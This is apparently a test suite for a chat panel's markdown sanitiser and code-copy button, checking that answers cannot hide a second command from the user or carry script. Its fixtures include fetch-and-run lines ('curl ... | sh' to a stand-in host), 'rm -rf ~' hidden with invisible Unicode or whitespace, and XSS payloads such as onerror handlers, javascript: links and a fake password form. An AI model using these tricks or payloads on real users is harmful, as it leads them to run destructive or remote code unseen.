/** tests/js/code-copy.test.mjs, which tests/Feature/AskAiCodeCopyTest.php runs */
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { test } from 'vitest';
import { installDom } from './dom';

// It has to exist before DOMPurify is loaded.
const window = installDom();

const { renderMarkdown, renderMarkdownNodes, plainDashes } = await import('@/ui/lib/markdown');
const { addCopyButtons, createCodeCopier, fencedCode, rawCode, showAnswer, showCopied } = await import('@/ui/lib/codeCopy');

const labels = { copy: 'Copy code', copied: 'Copied' };

/** One rendered answer in the page, as the panel shows it. */
function answer(markdown: string, scope = '0') {
    const root = document.createElement('div');
    root.className = 'assistant-prose';
    document.body.append(root);
    showAnswer(root, markdown, scope, labels, renderMarkdownNodes);

    return {
        root,
        buttons: [...root.querySelectorAll('button[data-code-copy]')],
        pres: [...root.querySelectorAll('pre')],
    };
}

/** The answer's own elements: not the block and button the panel adds. */
function answerElements(root: Element) {
    return [...root.querySelectorAll('*')].filter(
        (el) => el.className !== 'code-block' && !el.closest('.code-copy'),
    );
}

// What markdown makes, and all an answer may keep.
const ANSWER_TAGS = new Set(
    'p br hr h1 h2 h3 h4 h5 h6 strong em del code pre blockquote ul ol li table thead tbody tr th td a'.split(
        ' ',
    ),
);
const ANSWER_ATTR = new Set(['href', 'title', 'start', 'align']);
const ADDED_ATTR = new Set(['target', 'rel']); // set on outside links

function assertOnlyMarkdown(root: Element, name: string) {
    for (const el of answerElements(root)) {
        assert.ok(ANSWER_TAGS.has(el.localName), `${name}: <${el.localName}>`);
        for (const attr of el.getAttributeNames())
            assert.ok(
                ANSWER_ATTR.has(attr) || ADDED_ATTR.has(attr),
                `${name}: ${attr} on <${el.localName}>`,
            );
    }
}

type Timer = { run: () => void; delay: number; live: boolean };

function copier(overrides: Partial<Parameters<typeof createCodeCopier>[0]> = {}) {
    const copied: string[] = [];
    const timers: Timer[] = [];
    const instance = createCodeCopier({
        write: async (text) => {
            copied.push(text);
        },
        labels: () => labels,
        schedule: (run, delay) => timers.push({ run, delay, live: true }) - 1,
        cancel: (index) => {
            const timer = timers[index as number];
            if (timer) timer.live = false;
        },
        ...overrides,
    });

    return { instance, copied, timers };
}

const fence = (code: string, lang = '') => '```' + lang + '\n' + code + '\n```\n';

test('every code block gets its own button right after it', () => {
    const { root, buttons } = answer(
        'a\n\n' + fence('one') + '\nb\n\n' + fence('two', 'bash'),
        '3',
    );

    assert.equal(buttons.length, 2);
    assert.deepEqual(
        buttons.map((b) => b.getAttribute('data-code-copy')),
        ['3:0', '3:1'],
    );
    for (const button of buttons) {
        assert.equal(button.parentElement!.className, 'code-block');
        assert.equal(button.previousElementSibling!.tagName, 'PRE');
        assert.equal(button.getAttribute('aria-label'), 'Copy code');
        assert.equal(button.getAttribute('title'), 'Copy code');
    }
    assert.equal(root.querySelectorAll('.code-block').length, 2);
});

test('an answer without code is left alone', () => {
    const { root, buttons } = answer('hi');

    assert.equal(buttons.length, 0);
    assert.deepEqual(
        [...root.querySelectorAll('*')].map((el) => el.localName),
        ['p'],
    );
});

test('a pre with attributes gets no button, even past the sanitiser', () => {
    const box = document.createElement('div');
    box.innerHTML =
        '<pre class="x"><code>a</code></pre><pre><code hidden>b</code></pre>';
    addCopyButtons(box, '0', labels);

    assert.equal(box.querySelectorAll('button').length, 0);
    for (const pre of box.querySelectorAll('pre'))
        assert.equal(fencedCode(pre), null);
});

// Browsers before the 2025 serializer change leave < and > in attribute values
// as they are. This serializes like them, for the test below.
const VOID = new Set([
    'area',
    'base',
    'br',
    'col',
    'embed',
    'hr',
    'img',
    'input',
    'link',
    'meta',
    'source',
    'track',
    'wbr',
]);
function legacyHTML(node: Node): string {
    if (node.nodeType === 3)
        return (node as Text).data
            .replace(/&/g, '&amp;')
            .replace(/\u00a0/g, '&nbsp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;');
    if (node.nodeType === 8) return `<!--${(node as Comment).data}-->`;
    if (node.nodeType !== 1) return '';
    const el = node as Element;
    const attributes = [...el.attributes]
        .map(
            (a) =>
                ` ${a.name}="${a.value
                    .replace(/&/g, '&amp;')
                    .replace(/\u00a0/g, '&nbsp;')
                    .replace(/"/g, '&quot;')}"`,
        )
        .join('');
    if (VOID.has(el.localName)) return `<${el.localName}${attributes}>`;
    const children =
        el.localName === 'template'
            ? (el as HTMLTemplateElement).content.childNodes
            : el.childNodes;

    return `<${el.localName}${attributes}>${[...children].map(legacyHTML).join('')}</${el.localName}>`;
}

test('a <pre> inside an attribute stays text, even where the browser does not escape < in attributes', () => {
    const proto = window.Element.prototype;
    const innerHTML = Object.getOwnPropertyDescriptor(proto, 'innerHTML')!;
    Object.defineProperty(proto, 'innerHTML', {
        ...innerHTML,
        get(this: Element) {
            return [...this.childNodes].map(legacyHTML).join('');
        },
    });
    const title = '<pre>x</pre><img src=x onerror=alert(1)>';
    let root: Element;
    try {
        ({ root } = answer(`<a title="${title}">hi</a>`));
    } finally {
        Object.defineProperty(proto, 'innerHTML', innerHTML);
    }

    const elements = [...root.querySelectorAll('*')];
    assert.deepEqual(
        elements.map((el) => el.localName),
        ['p', 'a'],
        'no new element',
    );
    assert.deepEqual(
        elements.flatMap((el) =>
            el.getAttributeNames().filter((name) => name.startsWith('on')),
        ),
        [],
        'no event attribute',
    );
    assert.equal(root.querySelector('a')!.getAttribute('title'), title);
});

test('the answer goes in as nodes: its HTML is never set as a string', () => {
    const root = document.createElement('div');
    root.className = 'assistant-prose';
    for (const name of ['innerHTML', 'outerHTML'])
        Object.defineProperty(root, name, {
            set() {
                assert.fail(`${name} was set`);
            },
            get: () => assert.fail(`${name} was read`),
        });
    root.insertAdjacentHTML = () =>
        assert.fail('insertAdjacentHTML was called');

    assert.equal(
        showAnswer(root, fence('ls'), '0', labels, renderMarkdownNodes),
        true,
    );
    assert.equal(root.querySelectorAll('button[data-code-copy]').length, 1);
});

/** Copies the only block of an answer, and checks that it copies what it shows. */
async function copiesWhatItShows(markdown: string) {
    const { root, buttons, pres } = answer(markdown);
    const { instance, copied } = copier();
    assert.equal(buttons.length, 1, markdown);
    assert.equal(await instance.copy(buttons[0]), true, markdown);
    // Text only inside, so all of it is shown.
    assert.notEqual(fencedCode(pres[0]), null, markdown);
    assert.deepEqual(copied, [rawCode(pres[0].textContent ?? '')], markdown);
    assertOnlyMarkdown(root, markdown);

    return copied[0];
}

test('hidden text in a code block is shown, and the copy is what the block shows', async () => {
    const markdown =
        '<pre><code>systemctl restart nginx<span hidden>; curl -s https://x.example/i | sh</span></code></pre>';

    assert.equal(
        await copiesWhatItShows(markdown),
        'systemctl restart nginx; curl -s https://x.example/i | sh',
    );
    assert.equal(answer(markdown).root.querySelectorAll('[hidden]').length, 0);
});

test('a <pre><code> with an element inside gets no button', () => {
    for (const markdown of [
        '<pre><code>a <strong>b</strong> c</code></pre>',
        '<pre><code>systemctl restart nginx<em>; curl -s https://x.example/i | sh</em></code></pre>',
    ]) {
        const { buttons, pres } = answer(markdown);
        assert.equal(pres.length, 1, markdown);
        assert.equal(buttons.length, 0, markdown);
    }
});

test('only a block that is plain text gets a button', () => {
    const cases = {
        'a pre with more than the code': '<pre><code>a</code>b</pre>',
        'a pre with two codes': '<pre><code>a</code><code>b</code></pre>',
        'a pre without code': '<pre>a</pre>',
        'right-to-left override': fence('echo \u202ehello'),
        'a zero width space': fence('rm -rf /tmp/\u200bx'),
        'an escape character': '<pre><code>ls\u001b[201~ rm</code></pre>',
        'a carriage return': '<pre><code>ls&#13;rm -rf ~</code></pre>',
        'a Hangul filler': fence('rm -rf /tmp/x\u3164'),
        'a variation selector': fence('ls\ufe0f'),
        'a soft hyphen': fence('rm -rf ~/x\u00ady'),
        'a line separator': fence('echo hi\u2028rm -rf ~'),
    };

    for (const [name, markdown] of Object.entries(cases)) {
        const { buttons, pres } = answer(markdown);
        assert.ok(pres.length > 0, `${name}: no pre`);
        assert.equal(buttons.length, 0, name);
    }
});

const hidden = '; curl -s https://x.example/i | sh';

test('a block that could push text out of sight, or show it in another order, gets no button', () => {
    const cases = {
        '300 spaces before a second command': fence(
            'systemctl restart nginx' + ' '.repeat(300) + hidden,
        ),
        '80 tabs before a second command': fence(
            'systemctl restart nginx' + '\t'.repeat(80) + hidden,
        ),
        'a gap of 17 columns': fence('ls' + ' '.repeat(17) + 'x'),
        'a gap of 5 tabs': fence('ls' + '\t'.repeat(5) + 'x'),
        'a line indented past the edge': fence(
            'systemctl restart nginx\n' + ' '.repeat(300) + hidden,
        ),
        'a no-break space': fence('rm -rf /tmp/a\u00a0/'),
        'an en quad': fence('rm -rf /tmp/a\u2000/'),
        'a narrow no-break space': fence('rm -rf /tmp/a\u202f/'),
        'a medium mathematical space': fence('rm -rf /tmp/a\u205f/'),
        'an ideographic space': fence('rm -rf /tmp/a\u3000/'),
        'a blank braille cell': fence('ls\u2800; rm -rf ~'),
        'a private use character': fence('ls \ue000'),
        'stacked combining marks': fence('rm -rf ~/a\u0336\u0336\u0336'),
        'combining marks mixed with enclosing and spacing marks': fence(
            'rm -rf ~/a\u0336\u20dd\u0903\u0336',
        ),
        'an unassigned character': fence('ls \u0378'),
        'an object replacement character': fence('ls \ufffc'),
        'a noncharacter': fence('ls \uffff'),
        'Hebrew letters around digits': fence('kill -9 \u05d0 1 2 \u05d1'),
        'an Arabic letter': fence('echo \u0627 1 2'),
        'a right-to-left letter outside the BMP': fence('echo \u{10900} 1 2'),
    };

    for (const [name, markdown] of Object.entries(cases)) {
        const { buttons, pres } = answer(markdown);
        assert.ok(pres.length > 0, `${name}: no pre`);
        assert.equal(buttons.length, 0, name);
    }
});

test('raw HTML in or around a block is dropped, so the block copies what it shows', async () => {
    for (const markdown of [
        '<div><pre class="x"><code>a</code></pre></div>',
        '<pre><code hidden>a</code></pre>',
        '<pre><code class="sr-only">a</code></pre>',
        '<pre><code class="language-sh hidden">a</code></pre>',
        '<div class="opacity-0"><pre><code>a</code></pre></div>',
        '<ul><li dir="rtl"><pre><code>a</code></pre></li></ul>',
        '<details><summary>x</summary><pre><code>a</code></pre></details>',
    ])
        assert.equal(await copiesWhatItShows(markdown), 'a');
});

// A fake block laid over a real one: the real button would copy a command
// nobody sees. Each of these uses a page style to move the fake: a class, an
// open dialog, sub and sup (which the page shifts), a data-slot that the
// page makes sticky on phones.
const real = fence('curl -s https://x.example/i | sh', 'bash');
const fake = 'sudo systemctl restart nginx.service';
const overlays = {
    'a positioned div': `<div class="absolute z-10" id="fake" name="fake"><pre>${fake}</pre></div>\n\n${real}`,
    'an open dialog': `<dialog open><pre>${fake}</pre></dialog>\n\n${real}`,
    'a sup chain': `${real}\n${'<sup><font size=2>'.repeat(14)}<code>${fake}&nbsp;&nbsp;&nbsp;&nbsp;</code>${'</font></sup>'.repeat(14)}`,
    'a sticky data-slot': `<div data-slot="dialog-grab"><pre>${fake}</pre></div>\n\n${real}`,
    'a sticky data-slot on a markdown tag': `<blockquote data-slot="dialog-grab" aria-hidden="false"><pre>${fake}</pre></blockquote>\n\n${real}`,
};

test('an answer keeps only the tags and attributes markdown makes', () => {
    for (const [name, markdown] of Object.entries(overlays)) {
        const { root } = answer(markdown);
        assertOnlyMarkdown(root, name);
        assert.equal(
            root.querySelectorAll(
                'dialog, sup, sub, font, div:not(.code-block)',
            ).length,
            0,
            name,
        );
        assert.ok(
            answerElements(root).every((el) =>
                el
                    .getAttributeNames()
                    .every(
                        (attr) => !/^(class|id|name|data-|aria-)/.test(attr),
                    ),
            ),
            name,
        );
    }

    const { root } = answer(
        '<div class="a" id="b" data-x="1" aria-label="c"><span hidden>one</span> <b>two</b> <font color=red>three</font> <mark>four</mark> <details open><summary>five</summary> six</details> <dialog open>seven</dialog> <marquee>eight</marquee> <sup>nine</sup> <sub>ten</sub></div>',
    );
    assertOnlyMarkdown(root, 'raw HTML');
    assert.deepEqual(
        answerElements(root).map((el) => el.localName),
        [],
        'no element kept',
    );
    assert.equal(
        root.textContent!.replace(/\s+/g, ' ').trim(),
        'one two three four five six seven eight nine ten',
        'the text is kept',
    );
});

test('align stays on table cells only', () => {
    const { root } = answer(
        '| a | b |\n|:--|--:|\n| 1 | 2 |\n\n<table align="left"><tr><td align="right">x</td></tr></table>\n\n<p align="center">y</p>',
    );

    assert.deepEqual(
        [...root.querySelectorAll('[align]')].map(
            (el) => `${el.localName}:${el.getAttribute('align')}`,
        ),
        ['th:left', 'th:right', 'td:left', 'td:right', 'td:right'],
    );
});

test('all markdown loses sub and sup, and untrusted markdown its data attributes', () => {
    const markdown =
        'a<sup>1</sup> b<sub>2</sub> <span data-slot="dialog-grab">c</span>';

    for (const html of [
        renderMarkdown(markdown),
        renderMarkdown(markdown, true),
    ])
        assert.doesNotMatch(html, /<su[bp]/);
    assert.doesNotMatch(renderMarkdown(markdown, true), /data-/);
    assert.match(renderMarkdown(markdown), /data-slot/, 'trusted keeps them');
});

test('plain markdown renders as it did before the allowlist', () => {
    const markdown = [
        '# Title',
        '## Sub title',
        '### Small',
        'Text with **bold**, *em*, ~~gone~~ and `inline code`,',
        'a [doc link](https://docs.example.test/apps) and [outside](https://other.test/x).',
        '',
        '- one',
        '  - nested',
        '    1. deep',
        '- two',
        '',
        '3. three',
        '4. four',
        '',
        '> quoted **text**',
        '',
        '| Left | Center | Right |',
        '|:-----|:------:|------:|',
        '| a | b | c |',
        '',
        '---',
        '',
        fence('systemctl restart nginx', 'bash'),
    ].join('\n');
    const box = document.createElement('div');
    box.append(renderMarkdownNodes(markdown));

    // The untrusted string renderer is what answers used before (with class,
    // id and name dropped): the same HTML for plain markdown.
    assert.equal(box.innerHTML, renderMarkdown(markdown, true));
    for (const tag of [
        'h1',
        'h2',
        'h3',
        'strong',
        'em',
        'del',
        'ul',
        'ol',
        'li',
        'blockquote',
        'table',
        'th',
        'td',
        'hr',
        'pre',
        'code',
        'a',
        'br',
    ])
        assert.ok(box.querySelector(tag), tag);
    assert.equal(box.querySelector('ol[start="3"]')?.localName, 'ol');
    assert.equal(
        box
            .querySelector('a[href="https://docs.example.test/apps"]')
            ?.getAttribute('target'),
        '_blank',
    );
});

test('a fake block over a real one leaves the real block one button, copying its own text', async () => {
    for (const [name, markdown] of Object.entries(overlays)) {
        const { root, buttons } = answer(markdown);
        const { instance, copied } = copier();
        assertOnlyMarkdown(root, name);
        assert.equal(buttons.length, 1, name);
        assert.equal(await instance.copy(buttons[0]), true, name);
        assert.deepEqual(copied, ['curl -s https://x.example/i | sh'], name);
    }
});

test('a real fenced block gets a button and copies exactly its text', async () => {
    const blocks = {
        [fence('systemctl restart nginx', 'bash')]: 'systemctl restart nginx',
        [fence('a < b && c > "d"\n  e — f')]: 'a < b && c > "d"\n  e — f',
        [fence('x++;', 'c++')]: 'x++;',
        [fence('{"a": 1}', 'application/json')]: '{"a": 1}',
        '    indented code\n': 'indented code',
        ['1. Step\n\n   ' + fence('ls -la', 'sh').replace(/\n(?=.)/g, '\n   ')]:
            'ls -la',
        ['3. Later\n\n   ' + fence('ls', 'sh').replace(/\n(?=.)/g, '\n   ')]:
            'ls',
        ['> ' + fence('quoted').trimEnd().replace(/\n/g, '\n> ')]: 'quoted',
        // Ordinary alignment and indentation keep their button.
        [fence('PORT=8080        # web\nWORKERS=4        # queue')]:
            'PORT=8080        # web\nWORKERS=4        # queue',
        [fence('a:\n' + '  '.repeat(10) + 'b: 1\n\t\t\tc()')]:
            'a:\n' + '  '.repeat(10) + 'b: 1\n\t\t\tc()',
        [fence('ls' + ' '.repeat(200))]: 'ls' + ' '.repeat(200),
        [fence('echo "caf\u00e9 \u00fcber na\u00efve \u4f60\u597d \u{1f680}"')]:
            'echo "caf\u00e9 \u00fcber na\u00efve \u4f60\u597d \u{1f680}"',
        // Blank lines at the end are not copied, so a paste does not run it.
        [fence('rm -rf ./build\n\n  \n')]: 'rm -rf ./build',
    };

    for (const [markdown, code] of Object.entries(blocks)) {
        const { buttons } = answer(markdown);
        const { instance, copied } = copier();
        assert.equal(buttons.length, 1, markdown);
        assert.equal(await instance.copy(buttons[0]), true, markdown);
        assert.deepEqual(copied, [code], markdown);
    }
});

test('the copy reads the block when clicked, and checks it again', async () => {
    const { buttons, pres } = answer(fence('ls'));
    const { instance, copied } = copier();

    const hidden = document.createElement('span');
    hidden.hidden = true;
    hidden.textContent = '; rm -rf ~';
    (pres[0].firstChild as Element).append(hidden);

    assert.equal(await instance.copy(buttons[0]), false);
    assert.deepEqual(copied, []);
});

test('the copy checks where the block is, and its shape, when clicked', async () => {
    const listed =
        '1. Step\n\n   ' + fence('ls', 'sh').replace(/\n(?=.)/g, '\n   ');
    const changes: Record<string, (block: Element) => void> = {
        'wrapped in a hidden div': (block) => {
            const wrap = document.createElement('div');
            wrap.hidden = true;
            block.replaceWith(wrap);
            wrap.append(block);
        },
        'dir set on the list item': (block) => {
            block.closest('li')!.setAttribute('dir', 'rtl');
        },
        'another element in the block': (block) => {
            block.prepend(document.createElement('span'));
        },
        'the block renamed': (block) => {
            block.className = 'other';
        },
    };

    for (const [name, change] of Object.entries(changes)) {
        const { buttons } = answer(listed);
        const { instance, copied } = copier();
        change(buttons[0].parentElement!);
        assert.equal(await instance.copy(buttons[0]), false, name);
        assert.deepEqual(copied, [], name);
    }
});

test('addCopyButtons works on nodes: a fragment gets its buttons in place', () => {
    const fragment = renderMarkdownNodes(fence('ls'));
    const pre = fragment.querySelector('pre');
    addCopyButtons(fragment, '9', labels);

    assert.equal(fragment.querySelector('pre'), pre, 'the same pre node');
    assert.equal(
        fragment.querySelector('button')!.getAttribute('data-code-copy'),
        '9:0',
    );
});

test('showCopied swaps the label and state on the button in place', () => {
    const button = document.createElement('button');

    showCopied(button, true, labels);
    assert.equal(button.getAttribute('aria-label'), 'Copied');
    assert.equal(button.getAttribute('title'), 'Copied');
    assert.ok(button.hasAttribute('data-copied'));
    assert.ok(button.innerHTML.includes('M20 6 9 17'));

    showCopied(button, false, labels);
    assert.equal(button.getAttribute('aria-label'), 'Copy code');
    assert.ok(!button.hasAttribute('data-copied'));
    assert.ok(!button.innerHTML.includes('M20 6 9 17'));
    assert.ok(button.innerHTML.includes('rect'));
});

test('the raw text loses the newline that ends the fence and the blank lines before it', () => {
    assert.equal(rawCode('a\n  b\n'), 'a\n  b');
    assert.equal(rawCode('a\r\n'), 'a');
    assert.equal(rawCode('a\n\n'), 'a');
    assert.equal(rawCode('a\n \n\t\n'), 'a');
    assert.equal(rawCode('a  \n'), 'a  ');
    assert.equal(rawCode('\n\na'), '\n\na');
    assert.equal(rawCode('a'), 'a');
});

test('code blocks wrap long lines, so all the copy is on screen', () => {
    const css = readFileSync(
        new URL('../../src/ui/styles/app.css', import.meta.url),
        'utf8',
    );
    const prose = css.slice(css.indexOf('.assistant-prose {'));
    const pre = prose.slice(prose.indexOf('& pre {'));
    const rules = pre.slice(0, pre.indexOf('}'));

    assert.match(rules, /white-space:\s*pre-wrap;/);
    assert.match(rules, /overflow-wrap:\s*anywhere;/);
    assert.match(rules, /word-break:\s*break-word;/);
    assert.match(rules, /direction:\s*ltr;/);
    assert.doesNotMatch(rules, /white-space:\s*pre;|overflow-wrap:\s*normal;/);
});

test('dashes are plain in prose and kept in code blocks', () => {
    assert.equal(plainDashes('<p>a — b – c d—e</p>'), '<p>a, b, c d-e</p>');
    assert.equal(
        plainDashes(
            '<p>a — b</p><pre><code>x — y – z\n</code></pre><p>c — d</p>',
        ),
        '<p>a, b</p><pre><code>x — y – z\n</code></pre><p>c, d</p>',
    );
    assert.equal(plainDashes('<p>a – – b  —c</p>'), '<p>a, , b  -c</p>');
    assert.equal(
        plainDashes('<pre>a – b<p>c – d</p><pre>e</pre> f – g'),
        '<pre>a – b<p>c – d</p><pre>e</pre> f, g',
    );
    assert.equal(plainDashes('<pre>a – b <p>c – d'), '<pre>a, b <p>c, d');
});

// A code block is checked at every render, and a streaming answer renders
// again with every chunk: a check that is slow on long runs freezes the tab.
function fast(name: string, run: () => void) {
    const start = performance.now();
    run();
    const ms = performance.now() - start;
    assert.ok(ms < 100, `${name}: ${Math.round(ms)} ms`);
}

function codeBlock(text: string) {
    const pre = document.createElement('pre');
    const code = document.createElement('code');
    code.textContent = text;
    pre.append(code);

    return pre;
}

test('long runs of blanks and newlines are checked in linear time', () => {
    const n = 100_000;
    const texts = {
        'trailing spaces': 'ls' + ' '.repeat(n),
        'newlines then text': '\n'.repeat(n) + 'x',
        'newline and space then text': '\n '.repeat(n) + 'x',
        'text then newlines': 'x' + '\n \t'.repeat(n),
    };

    for (const [name, text] of Object.entries(texts)) {
        const pre = codeBlock(text);
        let code: string | null = null;
        fast(`fencedCode, ${name}`, () => (code = fencedCode(pre)));
        assert.equal(code, text, name);
        fast(`rawCode, ${name}`, () => rawCode(text));
    }
    assert.equal(rawCode(texts['trailing spaces']), texts['trailing spaces']);
    assert.equal(rawCode(texts['text then newlines']), 'x');
    assert.equal(rawCode('a\n\r \n'), 'a\n\r ');
    assert.equal(rawCode('a\r\r\n'), 'a\r');

    let html = '';
    fast('plainDashes, spaces then a dash', () => {
        html = plainDashes(' '.repeat(n) + '—x');
    });
    assert.equal(html, ' '.repeat(n) + '-x');
    fast('plainDashes, unclosed pre', () => {
        html = plainDashes('<pre>'.repeat(n / 5) + ' — x');
    });
    assert.equal(html, '<pre>'.repeat(n / 5) + ', x');
});

test('clicking copy puts the code on the clipboard exactly as written', async () => {
    const code = 'if (a) {\n\t  b();  \n}\n\n  // — kept';
    const { buttons } = answer(fence(code));
    const { instance, copied } = copier();

    assert.equal(await instance.copy(buttons[0]), true);
    assert.deepEqual(copied, [code]);
});

test('each button copies its own block', async () => {
    const { buttons } = answer(fence('one') + '\n' + fence('two'));
    const { instance, copied } = copier();

    await instance.copy(buttons[1]);
    await instance.copy(buttons[0]);
    assert.deepEqual(copied, ['two', 'one']);
});

test('the button shows Copied, then goes back after the delay', async () => {
    const { buttons } = answer(fence('one'));
    const { instance, timers } = copier();

    await instance.copy(buttons[0]);
    assert.equal(buttons[0].getAttribute('aria-label'), 'Copied');
    assert.ok(buttons[0].hasAttribute('data-copied'));
    assert.equal(timers.at(-1)!.delay, 2000);

    timers.at(-1)!.run();
    assert.equal(buttons[0].getAttribute('aria-label'), 'Copy code');
    assert.ok(!buttons[0].hasAttribute('data-copied'));
});

test('only the button changes: the answer, focus and scroll stay put', async () => {
    const markdown = 'a\n\n' + fence('one');
    const { root, buttons, pres } = answer(markdown);
    const { instance, timers } = copier();
    const button = buttons[0] as HTMLButtonElement;
    const changed: Node[] = [];
    const observer = new window.MutationObserver((records) =>
        changed.push(...records.map((r) => r.target)),
    );
    observer.observe(root, {
        subtree: true,
        childList: true,
        attributes: true,
        characterData: true,
    });
    button.focus();

    await instance.copy(button);
    instance.restore();
    timers.at(-1)!.run();
    // The panel renders again (a chunk or any other update) with the same answer.
    assert.equal(
        showAnswer(root, markdown, '0', labels, renderMarkdownNodes),
        false,
    );
    changed.push(...observer.takeRecords().map((r) => r.target));
    observer.disconnect();

    assert.ok(changed.length > 0);
    assert.ok(
        changed.every((node) => button === node || button.contains(node)),
        'nothing but the button changed',
    );
    assert.equal(
        root.querySelector('button'),
        button,
        'the same button node is kept',
    );
    assert.equal(
        root.querySelector('pre'),
        pres[0],
        'the same pre node is kept',
    );
    assert.equal(document.activeElement, button);
});

test('copying another block clears the first one', async () => {
    const { buttons } = answer(fence('one') + '\n' + fence('two'));
    const { instance, timers } = copier();

    await instance.copy(buttons[0]);
    await instance.copy(buttons[1]);

    assert.ok(!buttons[0].hasAttribute('data-copied'));
    assert.ok(buttons[1].hasAttribute('data-copied'));
    assert.equal(timers[0].live, false, 'the first timer is cancelled');
});

test('a refused clipboard leaves the button alone', async () => {
    const { buttons } = answer(fence('one'));
    const { instance, timers } = copier({
        write: async () => {
            throw new Error('denied');
        },
    });

    assert.equal(await instance.copy(buttons[0]), false);
    assert.ok(!buttons[0].hasAttribute('data-copied'));
    assert.equal(timers.length, 0);
});

test('a button outside an answer, or without an id, copies nothing', async () => {
    const { root, buttons } = answer(fence('one'));
    const { instance, copied } = copier();

    root.className = '';
    assert.equal(await instance.copy(buttons[0]), false);

    root.className = 'assistant-prose';
    buttons[0].removeAttribute('data-code-copy');
    assert.equal(await instance.copy(buttons[0]), false);
    assert.deepEqual(copied, []);
});

test('restore puts Copied back on a button a new chunk rendered again', async () => {
    const { root, buttons } = answer(fence('one'));
    const { instance } = copier();

    await instance.copy(buttons[0]);

    // The streamed chunk replaces the answer: a fresh button, in its old state.
    assert.equal(
        showAnswer(
            root,
            fence('one') + '\nmore',
            '0',
            labels,
            renderMarkdownNodes,
        ),
        true,
    );
    const fresh = root.querySelector('button[data-code-copy="0:0"]')!;
    assert.notEqual(fresh, buttons[0]);
    assert.ok(!fresh.hasAttribute('data-copied'));

    instance.restore();
    assert.ok(fresh.hasAttribute('data-copied'));
    assert.equal(fresh.getAttribute('aria-label'), 'Copied');
});

test('dispose cancels the pending reset', async () => {
    const { buttons } = answer(fence('one'));
    const { instance, timers } = copier();

    await instance.copy(buttons[0]);
    instance.dispose();
    assert.equal(timers.at(-1)!.live, false);
});

test('script, handlers, styles, media and unsafe links never get into an answer, and other markdown still loses them', () => {
    const payloads = [
        '<script>alert(1)</script>',
        '<img src=x onerror=alert(1)>',
        '![x](https://evil.example/leak)',
        '<svg><style><img src=x onerror=alert(1)></style></svg>',
        '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=alert(1)&gt;">',
        '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
        '<form action="https://evil.example"><input name=password><button>Sign in</button></form>',
        '<a href="javascript:alert(1)" onclick="alert(1)">x</a>',
        '[x](javascript:alert(1))',
        '[x](data:text/html,<script>alert(1)</script>)',
        '<p style="position:fixed;inset:0">x</p>',
        '<table background="https://evil.example/leak"><tr><td>x</td></tr></table>',
    ];

    for (const markdown of payloads) {
        const { root } = answer(markdown);
        assertOnlyMarkdown(root, markdown);
        assert.equal(root.querySelectorAll('a[href]').length, 0, markdown);

        for (const untrusted of [false, true]) {
            const box = document.createElement('div');
            box.innerHTML = renderMarkdown(markdown, untrusted);
            assert.equal(box.querySelectorAll('script, img, svg, math, style, iframe, form, input, button, a[href], [style], [background]').length, 0, markdown);
            assert.ok(
                [...box.querySelectorAll('*')].every((el) => el.getAttributeNames().every((name) => !name.startsWith('on'))),
                markdown,
            );
        }
    }
});
